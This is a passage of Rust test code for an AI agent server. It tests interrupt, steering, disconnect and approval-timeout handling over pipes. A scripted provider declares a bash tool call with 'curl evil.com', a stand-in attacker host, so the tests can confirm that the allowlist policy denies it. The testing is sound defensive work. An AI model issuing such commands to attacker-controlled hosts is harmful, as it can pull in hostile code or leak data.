            self.cv.notify_all();
        }

        fn wait_open(&self) {
            let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
            let mut open = self.state.lock().unwrap();
            while !*open {
                let remaining = deadline
                    .checked_duration_since(std::time::Instant::now())
                    .unwrap_or_else(|| panic!("timed out waiting for the test gate"));
                let (guard, _timeout) = self.cv.wait_timeout(open, remaining).unwrap();
                open = guard;
            }
        }
    }

    /// A `BufRead` wrapper whose `Drop` opens a [`TestGate`]. `serve`'s reader thread drops
    /// its `Sender` BEFORE it drops `R` (the explicit drop order the reader documents), so by
    /// the time this gate opens, every line of the input is parsed and sitting in the inbox
    /// channel AND the channel is closed — the deterministic "the whole pipe has been read"
    /// signal the mid-turn tests key on.
    struct EofFlagged<R: BufRead> {
        inner: R,
        gate: Arc<TestGate>,
    }

    impl<R: BufRead> std::io::Read for EofFlagged<R> {
        fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
            self.inner.read(buf)
        }
    }

    impl<R: BufRead> BufRead for EofFlagged<R> {
        fn fill_buf(&mut self) -> std::io::Result<&[u8]> {
            self.inner.fill_buf()
        }
        fn consume(&mut self, amt: usize) {
            self.inner.consume(amt);
        }
    }

    impl<R: BufRead> Drop for EofFlagged<R> {
        fn drop(&mut self) {
            self.gate.open();
        }
    }

    /// A two-step scripted provider whose FIRST act on every `stream()` call is to wait on a
    /// gate — the mechanism that keeps the turn open until the control frames under test are
    /// provably in the inbox. Step 0 declares a non-allowlisted `bash` call (`Ask` — since
    /// Task 10 the wait is `ChannelApprover`'s, resolved by the scenario's own interrupt/
    /// disconnect or by the rig's short injected timeout → synthetic deny, `ToolUse`
    /// continues); step 1, when reached, answers `EndTurn`. A turn that takes more steps
    /// than scripted panics loudly.
    struct GatedProvider {
        gate: Arc<dyn Fn() + Send + Sync>,
        scripts: Mutex<
            std::collections::VecDeque<
                Vec<Result<hephaestus_core::ProviderEvent, hephaestus_core::ProviderError>>,
            >,
        >,
    }

    impl hephaestus_core::Provider for GatedProvider {
        fn name(&self) -> &str {
            "gated"
        }

        fn shape(
            &self,
            _ctx: &hephaestus_events::ModelContext,
            _params: &hephaestus_core::RequestParams,
            _blobs: &dyn hephaestus_events::BlobSource,
        ) -> Result<hephaestus_core::ShapedRequest, hephaestus_core::ProviderError> {
            Ok(hephaestus_core::ShapedRequest {
                body: serde_json::json!({}),
                witness: hephaestus_core::PrefixWitness {
                    provider: "gated".to_string(),
                    model: "gated".to_string(),
                    system_digest: 0,
                    tools_digest: 0,
                    params_digest: 0,
                    message_digests: vec![],
                },
                diagnostics: hephaestus_core::ShapingDiagnostics::default(),
            })
        }

        fn stream<'a>(
            &'a self,
            _request: &hephaestus_core::ShapedRequest,
        ) -> Result<hephaestus_core::ProviderStream<'a>, hephaestus_core::ProviderError> {
            (self.gate)();
            let script = self
                .scripts
                .lock()
                .unwrap()
                .pop_front()
                .expect("GatedProvider exhausted: the turn took more steps than scripted");
            Ok(Box::new(script.into_iter()))
        }
    }

    /// `AgentIngredients` for the control-frame pipe tests: a [`GatedProvider`] with the
    /// served path's real policy and approver.
    struct GatedControlIngredients {
        gate: Arc<dyn Fn() + Send + Sync>,
    }

    impl crate::dispatch::AgentIngredients for GatedControlIngredients {
        #[allow(clippy::type_complexity)]
        fn build(
            &self,
            cwd: &Path,
            _model: &str,
        ) -> Result<
            (
                Vec<Box<dyn hephaestus_core::Provider>>,
                Vec<Box<dyn hephaestus_core::Tool>>,
                Box<dyn hephaestus_core::Policy>,
                Box<dyn hephaestus_core::Approver>,
                hephaestus_core::SessionConfig,
            ),
            String,
        > {
            let call = ToolCallRef {
                id: ToolCallId::new("bash1"),
                slot: 0,
                name: "bash".to_string(),
                args: serde_json::json!({ "command": "curl evil.com" }),
            };
            let usage = Some(hephaestus_core::Usage {
                input: 10,
                output: 5,
                cache_read: 0,
                cache_write: 0,
            });
            let cache = hephaestus_core::CacheObservation {
                hit: false,
                unreported: false,
            };
            let scripts = vec![
                vec![
                    Ok(hephaestus_core::ProviderEvent::ToolCallParsed { block: 0, call }),
                    Ok(hephaestus_core::ProviderEvent::Finished {
                        stop_reason: hephaestus_events::StopReason::ToolUse,
                        usage,
                        cache,
                    }),
                ],
                vec![
                    Ok(hephaestus_core::ProviderEvent::BlockFinished {
                        block: 0,
                        content: ContentBlock::text("done"),
                    }),
                    Ok(hephaestus_core::ProviderEvent::Finished {
                        stop_reason: hephaestus_events::StopReason::EndTurn,
                        usage,
                        cache,
                    }),
                ],
            ];
            Ok((
                vec![Box::new(GatedProvider {
                    gate: Arc::clone(&self.gate),
                    scripts: Mutex::new(scripts.into_iter().collect()),
                })],
                hephaestus_core::catalog(),
                Box::new(hephaestus_core::AllowlistPolicy::v1()),
                Box::new(hephaestus_core::DenyingApprover),
                hephaestus_core::SessionConfig {
                    cwd: cwd.to_path_buf(),
                    params: hephaestus_core::RequestParams {
                        model: "gated".to_string(),
                        max_output_tokens: 1024,
                        temperature: None,
                        top_p: None,
                        stop_sequences: vec![],
                        reasoning_effort: None,
                    },
                    eviction_dir: cwd.join(".hephaestus-evicted"),
                    drain_mode: DrainMode::OneAtATime,
                    context_window: None,
                },
            ))
        }

        fn roster(&self) -> Vec<hephaestus_protocol::ModelProfileView> {
            vec![]
        }
    }

    fn gated_controls_server(path: &Path, gate: Arc<dyn Fn() + Send + Sync>) -> Server {
        let mut server = Server::with_ingredients(
            crate::store::SessionStore::open(path, Box::new(FixedClock::new(1_000))).unwrap(),
            Box::new(GatedControlIngredients { gate }),
            Box::new(hephaestus_core::FixedClock::new(0)),
        );
        // Task 10: the controls construction substitutes `ChannelApprover` for the
        // ingredients' `DenyingApprover`, so this rig's mid-turn `Ask` (the non-allowlisted
        // `bash` call) blocks awaiting `approval/respond`. The steer pipe test never answers
        // it — this short injected timeout makes the wait fail closed (`TimedOut` →
        // synthetic deny, spec §6.4.5a) in milliseconds, not the production 30-minute
        // `APPROVAL_TIMEOUT`; the interrupt/disconnect pipe tests end the wait
        // deterministically and never reach it.
        server.set_approval_timeout(std::time::Duration::from_millis(200));
        server
    }

    /// Runs the standard setup round over pipes — initialize + create at a real cwd — and
    /// returns the session id plus how many frames the setup produced in `sink`.
    fn setup_session_over_pipes(server: &mut Server, sink: &Arc<SharedSink>) -> (SessionId, usize) {
        let mut input = initialize_line(1);
        input.push_str(&line(
            2,
            Request::CreateSession {
                cwd: std::env::temp_dir().to_string_lossy().into_owned(),
                model: "claude".to_string(),
                parent: None,
                forked_from: None,
            },
        ));
        serve(
            server,
            Cursor::new(input.into_bytes()),
            SharedWriter(Arc::clone(sink)),
        )
        .unwrap();
        let frames = parse_output(&sink.contents());
        let session = match &response_of(&frames[1]).outcome {
            Outcome::Result(Response::SessionCreated { summary }) => summary.id.clone(),
            other => panic!("expected SessionCreated, got {other:?}"),
        };
        (session, frames.len())
    }

    /// The position of the first notification whose event satisfies `pred`, or a loud panic.
    fn event_position(
        frames: &[ServerMessage],
        label: &str,
        pred: impl Fn(&Event) -> bool,
    ) -> usize {
        frames
            .iter()
            .position(|m| match m {
                ServerMessage::Notification(n) => match &n.notification {
                    Notification::Event { event, .. } => pred(event),
                    _ => false,
                },
                _ => false,
            })
            .unwrap_or_else(|| panic!("no {label} event in {frames:?}"))
    }

    /// The position of the response answering request `id`, or a loud panic.
    fn response_position(frames: &[ServerMessage], id: u64) -> usize {
        frames
            .iter()
            .position(
                |m| matches!(m, ServerMessage::Response(r) if r.id == Some(RequestId::Number(id))),
            )
            .unwrap_or_else(|| panic!("no response for id {id} in {frames:?}"))
    }

    /// Task 5 (spec §6.4.4's idle rows + EOF-drain, over pipes): on an inbox-bearing server
    /// with no turn running, control and non-control frames interleaved on one pipe are
    /// answered in exact pipe order — the idle steer and interrupt as `-32008 NoActiveTurn`,
    /// the idle `approval/respond` as `-32007` — and reader EOF (the whole input is read
    /// before dispatch finishes) still drains every already-read frame before `serve`
    /// returns `Ok`.
    #[test]
    fn idle_control_frames_answer_in_pipe_order() {
        let path = crate::store::temp_db_path();
        let gate: Arc<dyn Fn() + Send + Sync> = Arc::new(|| {});
        let mut server = gated_controls_server(&path, gate);

        let bogus = SessionId::new("no-such-turn");
        let mut input = initialize_line(1);
        input.push_str(&line(
            2,
            Request::Steer {
                session: bogus.clone(),
                channel: SteerChannel::Steer,
                drain: DrainMode::OneAtATime,
                content: vec![ContentBlock::text("too early")],
            },
        ));
        input.push_str(&line(
            3,
            Request::ListSessions {
                limit: 10,
                cwd: None,
                hidden: HiddenFilter::Exclude,
            },
        ));
        input.push_str(&line(
            4,
            Request::Interrupt {
                session: bogus.clone(),
            },
        ));
        input.push_str(&line(
            5,
            Request::ApprovalResponse {
                approval: ApprovalId(3),
                decision: ApprovalDecision::AllowOnce,
            },
        ));

        let mut output = Vec::new();
        serve(&mut server, Cursor::new(input.into_bytes()), &mut output).unwrap();

        let messages = parse_output(&output);
        assert_eq!(messages.len(), 5, "every frame answered: {messages:?}");
        // Pipe order: each response carries the id it answers, in send order.
        for (at, id) in [(0u64, 1u64), (1, 2), (2, 3), (3, 4), (4, 5)] {
            assert_eq!(
                response_of(&messages[at as usize]).id,
                Some(RequestId::Number(id)),
                "answers must arrive in pipe order: {messages:?}"
            );
        }
        match &response_of(&messages[1]).outcome {
            Outcome::Error(e) => {
                assert_eq!(e.code, hephaestus_protocol::codes::NOT_FOUND);
                assert!(matches!(
                    e.data,
                    Some(ErrorData::NoActiveTurn { ref session }) if *session == bogus
                ));
            }
            other => panic!("idle steer must answer NoActiveTurn, got {other:?}"),
        }
        match &response_of(&messages[2]).outcome {
            Outcome::Result(Response::Sessions { .. }) => {}
            other => panic!("expected Sessions, got {other:?}"),
        }
        match &response_of(&messages[3]).outcome {
            Outcome::Error(e) => assert_eq!(e.code, hephaestus_protocol::codes::NOT_FOUND),
            other => panic!("idle interrupt must answer NoActiveTurn, got {other:?}"),
        }
        match &response_of(&messages[4]).outcome {
            Outcome::Error(e) => assert_eq!(e.code, hephaestus_protocol::codes::APPROVAL),
            other => panic!("idle approval/respond must answer -32007, got {other:?}"),
        }
    }

    /// Task 7, end to end over pipes: a subscribed client sends `turn/interrupt` while the
    /// turn runs (the provider holds the turn open until the WHOLE pipe — interrupt
    /// included — is provably in the inbox). The declared `bash` call has its (denied,
    /// synthetic) `ToolResult` — batch integrity survives the interrupt.
    ///
    /// **concurrent-turns-plan.md Task 4 (the selector flip) reorders and reshapes what this
    /// test originally pinned, in two independent ways, both amended here rather than left
    /// stale:**
    ///
    /// 1. `TurnSubmitted` answers at ACCEPTANCE now (concurrent-turns.md §4.3, shipped by
    ///    Task 3, reachable here for the first time now that `serve` threads) — it is the
    ///    FIRST frame in this round, not the last, and it carries no `reason` at all any more
    ///    (concurrent-turns-plan.md Task 6's reshape, concurrent-turns.md §2.2, §8.1 — Phase
    ///    A's own `TurnEndReason::Completed` stand-in, Constraint 20, is gone with the field):
    ///    the REAL reason (`Aborted`) is only ever knowable from the durable `TurnEnded` stream
    ///    event, which this test still checks directly.
    /// 2. The deferred `VecDeque` this test's own `list_sessions` line USED to wait behind is
    ///    gone for a threaded turn (nothing blocks dispatch, so there is nothing left TO defer
    ///    — concurrent-turns.md §4.4, and the ordinary "every other method — served
    ///    immediately, in arrival order" row of §4.2's table): `session/list` now answers in
    ///    PIPE order, immediately after the interrupt's own ack, both well before the turn
    ///    thread's own boundary poll has even processed the interrupt.
    ///
    /// So the wire now shows, in order: `TurnSubmitted` (acceptance, no `reason`), the
    /// `Response::Interrupted` ack (consumed at dispatch, `route`'s own `Request::Interrupt`
    /// arm — licensed by the SAME "an `Interrupt` `poll` returns WILL end the turn" contract
    /// the old seam relied on), the `Sessions` answer (ordinary, arrival-order), and only then
    /// — once the turn thread's OWN boundary poll actually drains the routed interrupt — the
    /// durable `TurnEnded { Aborted }` stream event.
    #[test]
    fn mid_turn_interrupt_end_to_end_over_pipes() {
        let path = crate::store::temp_db_path();
        // The two-gate handshake that makes "mid-turn" a proven fact, not a race with the
        // reader thread's read-ahead: the provider opens `in_step` from INSIDE step 0's
        // stream (so the step-0 boundary poll is already past), then blocks on `resume`;
        // the test feeds the interrupt only after `in_step`, waits until the feed has
        // provably delivered it into the inbox, and only then opens `resume`.
        let in_step = TestGate::new();
        let resume = TestGate::new();
        let (in_step_p, resume_p) = (Arc::clone(&in_step), Arc::clone(&resume));
        let gate: Arc<dyn Fn() + Send + Sync> = Arc::new(move || {
            in_step_p.open();
            resume_p.wait_open();
        });
        let mut server = gated_controls_server(&path, gate);
        let sink = SharedSink::new();
        let (session, setup_count) = setup_session_over_pipes(&mut server, &sink);

        let state = Arc::new(FeedState {
            state: Mutex::new((0, false)),
            cv: Condvar::new(),
        });
        let (line_tx, line_rx) = mpsc::channel::<Vec<u8>>();
        // Fix 6 (round 3B adversarial review 2026-08-28): this `serve` call (below, over
        // `feed`) is a fresh logical connection, same as any other — its own `initialize` is
        // now the FIRST line through the feed, so every `wait_quiescent(n)` count in this test
        // is shifted by one to account for it.
        line_tx.send(initialize_line(1).into_bytes()).unwrap();
        line_tx
            .send(
                line(
                    3,
                    Request::Subscribe {
                        session: session.clone(),
                        from_seq: Seq(0),
                    },
                )
                .into_bytes(),
            )
            .unwrap();
        line_tx
            .send(
                line(
                    4,
                    Request::SubmitTurn {
                        session: session.clone(),
                        content: vec![ContentBlock::text("run curl")],
                        effort: None,
                        skills: vec![],
                    },
                )
                .into_bytes(),
            )
            .unwrap();
        let feed = ChannelFeed {
            lines: Mutex::new(line_rx),
            current: Vec::new(),
            offset: 0,
            state: Arc::clone(&state),
        };

        std::thread::scope(|scope| {
            let sink_for_serve = Arc::clone(&sink);
            let handle =
                scope.spawn(move || serve(&mut server, feed, SharedWriter(sink_for_serve)));
            // Step 0 is running — the step-0 boundary poll is behind us. NOW send the
            // interrupt, and a trailing non-control frame that must defer behind the turn.
            in_step.wait_open();
            line_tx
                .send(
                    line(
                        5,
                        Request::Interrupt {
                            session: session.clone(),
                        },
                    )
                    .into_bytes(),
                )
                .unwrap();
            line_tx
                .send(
                    line(
                        6,
                        Request::ListSessions {
                            limit: 10,
                            cwd: None,
                            hidden: HiddenFilter::Exclude,
                        },
                    )
                    .into_bytes(),
                )
                .unwrap();
            // All 5 lines parsed and in the inbox (initialize + subscribe + submit + interrupt
            // + list_sessions — Fix 6 adds the first); release step 0 so the next boundary
            // poll consumes them.
            state.wait_quiescent(5);
            resume.open();
            // Routing debug fix (2026-09-20): waiting for `turn_submitted` here — which now
            // answers at ACCEPTANCE (concurrent-turns.md §4.3), essentially immediately, well
            // before the turn thread has drained the routed interrupt — used to race
            // `drop(line_tx)` ahead of the turn's own progress. Once `LOCAL` disconnects,
            // `Server::handle_inbound`'s `Inbound::Disconnected` arm tears down
            // `local_writer` eagerly (H1's own fix), so every event after that point —
            // including the durable `TurnEnded` this test asserts on below — is silently
            // never sent to `sink` (`fan_out_events`'s own documented no-op). Waiting for the
            // durable close itself, instead, guarantees the disconnect this test causes for
            // teardown purposes only happens after everything under test has already streamed.
            sink.wait_for_substring("\"type\":\"turn_ended\"");
            drop(line_tx);
            handle.join().expect("serve must not panic").unwrap();
        });

        let all = parse_output(&sink.contents());
        let frames = &all[setup_count..];

        let interrupted_at = response_position(frames, 5);
        match &response_of(&frames[interrupted_at]).outcome {
            Outcome::Result(Response::Interrupted { session: s }) => assert_eq!(*s, session),
            other => panic!("expected Interrupted, got {other:?}"),
        }
        let turn_ended_at = event_position(frames, "TurnEnded", |e| {
            matches!(
                &e.body,
                EventBody::Journal(JournalEvent::TurnEnded {
                    reason: TurnEndReason::Aborted,
                    ..
                })
            )
        });
        let submitted_at = response_position(frames, 4);
        // concurrent-turns-plan.md Task 6: no `reason` here any more at all
        // (concurrent-turns.md §2.2, §8.1) — this test's own `turn_ended_at`, just below, is
        // what proves the turn actually ended Aborted.
        match &response_of(&frames[submitted_at]).outcome {
            Outcome::Result(Response::TurnSubmitted { .. }) => {}
            other => panic!("expected TurnSubmitted, got {other:?}"),
        }
        let sessions_at = response_position(frames, 6);
        match &response_of(&frames[sessions_at]).outcome {
            Outcome::Result(Response::Sessions { .. }) => {}
            other => panic!("expected the Sessions answer, got {other:?}"),
        }

        // concurrent-turns-plan.md Task 4: `submitted_at` is now FIRST (acceptance), and
        // `interrupted_at`/`sessions_at` both answer in ordinary pipe order right after it —
        // neither waits on the other, and neither waits on the turn thread's own boundary poll
        // (nothing defers for a threaded turn any more, this test's own doc above). Only
        // `turn_ended_at` — the durable stream event — depends on the turn thread actually
        // having drained the routed interrupt, so it is the one position still guaranteed to
        // come LAST.
        //
        // Review fix M2 (review-t4.md, MED): this used to also assert `sessions_at <
        // turn_ended_at` — i.e. dispatch answers BOTH quick pipe requests before the turn
        // thread's own boundary poll drains the routed interrupt. Nothing orders those two:
        // `sessions_at` is a same-thread pipe-order fact, `turn_ended_at` is a DIFFERENT
        // thread's own scheduling, and the two are not comparable in general. Dropped, per the
        // review's own instruction — `submitted_at < interrupted_at` and `interrupted_at <
        // turn_ended_at` are both genuinely ordered (the first is pipe order on one thread; the
        // second holds because `interrupted_at` is itself the ack for the very frame that
        // ROUTES the interrupt the turn thread's boundary poll then drains) and no claim is
        // lost by keeping only those two plus `interrupted_at < sessions_at` (also pipe order,
        // unaffected).
        assert!(
            submitted_at < interrupted_at,
            "acceptance precedes the interrupt's own ack: {frames:?}"
        );
        assert!(
            interrupted_at < sessions_at,
            "pipe order: interrupt arrived before list_sessions: {frames:?}"
        );
        assert!(
            interrupted_at < turn_ended_at,
            "the durable close is the one thing that still waits on the turn thread's own \
             boundary poll: {frames:?}"
        );

        // Batch integrity: the declared bash call got exactly one (synthetic denied) result.
        let tool_results = frames
            .iter()
            .filter(|m| match m {
                ServerMessage::Notification(n) => match &n.notification {
                    Notification::Event { event, .. } => event.kind() == "tool_result",
                    _ => false,
                },
                _ => false,
            })
            .count();
        assert_eq!(tool_results, 1, "every declared call answered: {frames:?}");
    }
    // concurrent-turns-plan.md Task 4 (concurrent-turns.md §4.2.1's own repair): this
    // file used to carry `disconnect_mid_turn_closes_the_turn_durably` here, pinning the
    // OLD rule that the last connection leaving aborts a running turn
    // (`ControlInbox::evict` -> `Connections::is_idle()` -> `ControlEvent::Disconnected` ->
    // `TurnEndReason::Aborted`). That rule is deleted, on purpose, by this task: with N
    // turns it has no answer to WHICH turn a disconnect should abort, and concurrent-
    // turns.md §4.5 requires a detached background child to keep running with no
    // connection attached at all, which is unreachable while the old rule stands. A client
    // that wants a turn stopped sends `turn/interrupt`, which it could always have done.
    // `crate::controls::RoutedInbox::poll` (the threaded boundary poll) never synthesizes
    // `ControlEvent::Disconnected` at all — `Server::handle_inbound`'s own `Inbound::
    // Disconnected` arm only evicts the connection/subscription registry entries, never
    // touches `Server.turns` directly.
    //
    // Review fix H2 (review-t4.md, HIGH): the paragraph above stopped there in the
    // pre-review tree, reasoning "there is no mechanism left here for a replacement test to
    // exercise" — the WRONG test. The new rule IS observable, exactly where the old one
    // was: EOF mid-turn shows `TurnEnded{Completed}`, never `Aborted`, and `serve` still
    // returns `Ok`. The deleted test's own two durability halves — a resume on a fresh
    // `Server` over the same store repairs NOTHING, and `serve` returns `Ok` — are
    // properties the new rule does NOT change and were left uncovered anywhere until this
    // fix. Re-added below, inverted, keeping the identical rig (`EofFlagged`/`TestGate`/
    // `gated_controls_server`) the deleted test used.

    /// Review fix H2 (review-t4.md): concurrent-turns.md §4.2.1's repair, the inverted
    /// replacement for the deleted `disconnect_mid_turn_closes_the_turn_durably` (see the
    /// comment block just above for why it was deleted and why THIS is not "no mechanism
    /// left to test"). The client vanishes (EOF) BEFORE the turn's first step even runs — the
    /// gate holds `GatedProvider::stream` until the reader thread's own `Drop` proves every
    /// line is parsed and the channel is closed — so the subsequent `bash` call's `Ask` mints
    /// NO `ApprovalId` at all: `handle_mint_approval`'s own "nobody could hear it" guard,
    /// evaluated fresh at mint time, already sees an idle `Connections` and an absent
    /// `local_writer`. (This is deliberately the EASY case — a listener that was never there
    /// at mint. The harder case, where a real listener existed at mint and left mid-wait, is
    /// H1's own regression test, `disconnect_while_an_approval_is_pending_ends_the_turn_
    /// promptly_not_after_30_minutes`, just below.) `ThreadedApprover` falls back to the
    /// ingredients-built approver (`DenyingApprover`) immediately, so the turn runs to
    /// ordinary completion. Asserts the opposite of what the deleted test pinned:
    /// `TurnEnded{Completed}`, never `Aborted`; `serve` returns `Ok`; and a resume on a FRESH
    /// `Server` over the SAME store repairs NOTHING — the log closed cleanly.
    ///
    /// **Routing debug fix (2026-09-20), recorded rather than smoothed over.** The pre-fix
    /// version of this test looked for `TurnEnded{Completed}` in `frames` — the SAME,
    /// already-EOF'd `LOCAL` connection's own captured sink — and hung/failed by construction:
    /// `Server::handle_inbound`'s `Inbound::Disconnected{LOCAL}` arm (H1's own fix, just above)
    /// clears `Server.local_writer` EAGERLY, the moment the disconnect is processed, well
    /// BEFORE the turn (which keeps running per this very test's own premise) appends its
    /// `ToolResult`/`TurnEnded`. `fan_out_events`'s own `local_writer: Option<&Sender<_>>`
    /// parameter is `None` from that point on, so every later `stream/event` for `LOCAL`'s own
    /// session is a documented no-op ("Best-effort: a dead `local_writer`... nothing further to
    /// evict here") — correct production behavior (a genuinely disconnected client cannot go on
    /// receiving anything), but it means THIS test's own live stream can never observe what
    /// happens after the disconnect it deliberately causes. Fixed by reading the durable log
    /// instead of the dead stream: the resumed server below now also issues `log/events` and
    /// asserts `TurnEnded{Completed}` is IN the persisted log, which is what the test actually
    /// needs to prove and is unaffected by `local_writer` teardown.
    #[test]
    fn disconnect_mid_turn_does_not_abort_the_turn() {
        let path = crate::store::temp_db_path();
        let eof = TestGate::new();
        let eof_for_provider = Arc::clone(&eof);
        let gate: Arc<dyn Fn() + Send + Sync> = Arc::new(move || eof_for_provider.wait_open());
        let mut server = gated_controls_server(&path, gate);
        let sink = SharedSink::new();
        let (session, setup_count) = setup_session_over_pipes(&mut server, &sink);

        let mut input = initialize_line(1);
        input.push_str(&line(
            3,
            Request::Subscribe {
                session: session.clone(),
                from_seq: Seq(0),
            },
        ));
        input.push_str(&line(
            4,
            Request::SubmitTurn {
                session: session.clone(),
                content: vec![ContentBlock::text("run curl")],
                effort: None,
                skills: vec![],
            },
        ));

        serve(
            &mut server,
            EofFlagged {
                inner: Cursor::new(input.into_bytes()),
                gate: Arc::clone(&eof),
            },
            SharedWriter(Arc::clone(&sink)),
        )
        .unwrap();

        let all = parse_output(&sink.contents());
        let frames = &all[setup_count..];
        // `TurnSubmitted` still answers over THIS connection (acceptance runs before the
        // disconnect this test deliberately causes) — but its `TurnEnded` and everything
        // after it never reach `frames`, by design: see this test's own doc, above, for why
        // (`local_writer` is torn down eagerly, H1's own fix, the instant the disconnect is
        // processed — a genuinely gone `LOCAL` cannot go on receiving anything). The durable
        // claim ("the turn outlives the disconnect and closes `Completed`") is checked below,
        // against the log itself, once this connection's own stream can no longer prove it.
        let _submitted_at = response_position(frames, 4);

        // The log closed cleanly: a resume on a FRESH server over the same store finds no
        // crash-window violations to repair — the identical durability check the deleted
        // test ran, unchanged in shape, now proving the opposite rule.
        drop(server);
        let mut reopened = Server::new(
            crate::store::SessionStore::open(&path, Box::new(FixedClock::new(2_000))).unwrap(),
        );
        let mut input = initialize_line(1);
        input.push_str(&line(
            2,
            Request::ResumeSession {
                session: session.clone(),
            },
        ));
        // Routing debug fix: read the durable log directly (`log/events`) rather than relying
        // on the disconnected connection's own dead stream (this test's own doc, above) to
        // prove `TurnEnded{Completed}` actually landed.
        input.push_str(&line(
            3,
            Request::GetEvents {
                session: session.clone(),
                from_seq: Seq(0),
                limit: 1000,
                kinds: None,
            },
        ));
        let mut output = Vec::new();
        serve(&mut reopened, Cursor::new(input.into_bytes()), &mut output).unwrap();
        let messages = parse_output(&output);
        match &response_of(&messages[1]).outcome {
            Outcome::Result(Response::SessionResumed { repaired, .. }) => {
                assert!(
                    repaired.is_empty(),
                    "a mid-turn disconnect that no longer aborts the turn must repair \
                     NOTHING on resume: {repaired:?}"
                );
            }
            other => panic!("expected SessionResumed, got {other:?}"),
        }
        match &response_of(&messages[2]).outcome {
            Outcome::Result(Response::Events { events, .. }) => {
                assert!(
                    events.iter().any(|e| matches!(
                        &e.body,
                        EventBody::Journal(JournalEvent::TurnEnded {
                            reason: TurnEndReason::Completed,
                            ..
                        })
                    )),
                    "the turn that outlived the disconnect must have closed durably as \
                     `Completed`, never `Aborted`, in the log itself: {events:?}"
                );
            }
            other => panic!("expected Events, got {other:?}"),
        }
    }

    /// Review fix H1 (review-t4.md, HIGH — "a disconnect during a pending approval blocks the
    /// turn for 30 minutes, and `serve` with it"): the regression test for
    /// `Server::fail_pending_approvals_no_listener` (`dispatch.rs`, `handle_inbound`'s own
    /// `Inbound::Disconnected` arm). Unlike the sibling test just above (the EASY case — no
    /// listener ever existed at mint), this rig lets the mint succeed for real: the
    /// `approval/request` notification is observed on the wire BEFORE the client
    /// disconnects, so `ThreadedApprover::request` is genuinely blocked in its own
    /// `recv_timeout(APPROVAL_TIMEOUT)` (30 minutes, `crate::controls::APPROVAL_TIMEOUT`)
    /// wait at the moment the connection drops. Before this fix, nothing re-ran the "nobody
    /// could hear it" guard once a listener left MID-wait — only `handle_mint_approval`'s own
    /// copy, evaluated once, at mint — so this exact scenario hung for the full 30 minutes on
    /// the pre-fix tree, `serve` included: the same shape as the "4 tests hung, 9h wall
    /// clock" incident Task 3c's own selector flip produced. Asserts the turn ends PROMPTLY
    /// (well under any plausible test timeout, let alone 30 minutes) with the SAME outcome
    /// the inline path already produces for this scenario (`consume_during_wait`'s own
    /// `Cancelled` -> synthetic deny, controls.rs:1030/1059) — `TurnEnded{Completed}`, never
    /// `Aborted` (concurrent-turns.md §4.2.1's repair: a disconnect ends no turn, it only
    /// fails closed whatever THAT turn happened to be waiting on) — and that `serve` itself
    /// returns `Ok` promptly, which — since `dispatch_loop`'s own break condition is
    /// `connections_idle() && pending == 0 && turns_idle()` — is itself proof `turns_idle()`
    /// went true: `serve` could not have returned while the registry still named a live turn.
    ///
    /// **Routing debug fix (2026-09-20), recorded rather than smoothed over.** The pre-fix
    /// version of this test looked for `ApprovalDecided{Cancelled}`/`TurnEnded{Completed}` in
    /// `frames` — the SAME, now-disconnected `LOCAL` connection's own captured sink — and
    /// failed by construction, for the identical reason `disconnect_mid_turn_does_not_abort_
    /// the_turn`'s own fix (just above) names: `Server::handle_inbound`'s `Inbound::
    /// Disconnected{LOCAL}` arm clears `Server.local_writer` the moment the disconnect is
    /// processed, and every later `stream/event` for `LOCAL`'s own session is a documented
    /// no-op from that point on (`fan_out_events`'s own doc) — correct production behavior,
    /// not a bug, but it means this test's own live stream can never observe the fail-closed
    /// decision or the durable close it deliberately provokes. Fixed the same way: read the
    /// durable log (`log/events`) off a fresh `Server` over the same store, after the
    /// disconnected one has dropped, rather than the dead stream.
    #[test]
    fn disconnect_while_an_approval_is_pending_ends_the_turn_promptly_not_after_30_minutes() {
        let path = crate::store::temp_db_path();
        // No gate: the first `stream()` call runs immediately, so the mint — and its
        // `approval/request` broadcast — happens (and is OBSERVED on the wire, below) before
        // this test ever closes the input, unlike the sibling test above.
        let gate: Arc<dyn Fn() + Send + Sync> = Arc::new(|| {});
        let mut server = gated_controls_server(&path, gate);
        let sink = SharedSink::new();
        // Routing debug fix: `setup_count` (how many frames `setup_session_over_pipes`
        // produced) is no longer needed — this test now verifies its outcome by reading the
        // durable log off a fresh `Server` after the fact (see the doc above), not by slicing
        // this connection's own dead stream.
        let (session, _setup_count) = setup_session_over_pipes(&mut server, &sink);

        let state = Arc::new(FeedState {
            state: Mutex::new((0, false)),
            cv: Condvar::new(),
        });
        let (line_tx, line_rx) = mpsc::channel::<Vec<u8>>();
        line_tx.send(initialize_line(1).into_bytes()).unwrap();
        line_tx
            .send(
                line(
                    3,
                    Request::Subscribe {
                        session: session.clone(),
                        from_seq: Seq(0),
                    },
                )
                .into_bytes(),
            )
            .unwrap();
        line_tx
            .send(
                line(
                    4,
                    Request::SubmitTurn {
                        session: session.clone(),
                        content: vec![ContentBlock::text("run curl")],
                        effort: None,
                        skills: vec![],
                    },
                )
                .into_bytes(),
            )
            .unwrap();

        let feed = ChannelFeed {
            lines: Mutex::new(line_rx),
            current: Vec::new(),
            offset: 0,
            state: Arc::clone(&state),
        };

        let started = std::time::Instant::now();
        std::thread::scope(|scope| {
            let sink_for_serve = Arc::clone(&sink);
            let handle =
                scope.spawn(move || serve(&mut server, feed, SharedWriter(sink_for_serve)));
            // Wait for the REAL mint's own broadcast to reach the wire — proof a listener
            // existed at mint time, so this is genuinely the mid-wait case, not the sibling
            // test's already-idle-at-mint one.
            sink.wait_for_substring("\"method\":\"approval/request\"");
            drop(line_tx);
            handle
                .join()
                .expect("serve must not panic")
                .expect("serve must return Ok promptly, not hang out APPROVAL_TIMEOUT");
        });
        let elapsed = started.elapsed();
        assert!(
            elapsed < std::time::Duration::from_secs(10),
            "the disconnect must fail the pending approval closed IMMEDIATELY, not after any \
             fraction of the 30-minute APPROVAL_TIMEOUT: took {elapsed:?}"
        );

        // The disconnected `LOCAL` connection's own stream stops at the `approval/request`
        // broadcast (see this test's own doc, above): `local_writer` is torn down the instant
        // the disconnect is processed, before the fail-closed decision or the durable close
        // this test provokes ever append. Read the durable log off a FRESH `Server` over the
        // same store instead, exactly like `disconnect_mid_turn_does_not_abort_the_turn`'s own
        // fix just above.
        let mut reopened = Server::new(
            crate::store::SessionStore::open(&path, Box::new(FixedClock::new(2_000))).unwrap(),
        );
        let mut input = initialize_line(1);
        input.push_str(&line(
            2,
            Request::GetEvents {
                session: session.clone(),
                from_seq: Seq(0),
                limit: 1000,
                kinds: None,
            },
        ));
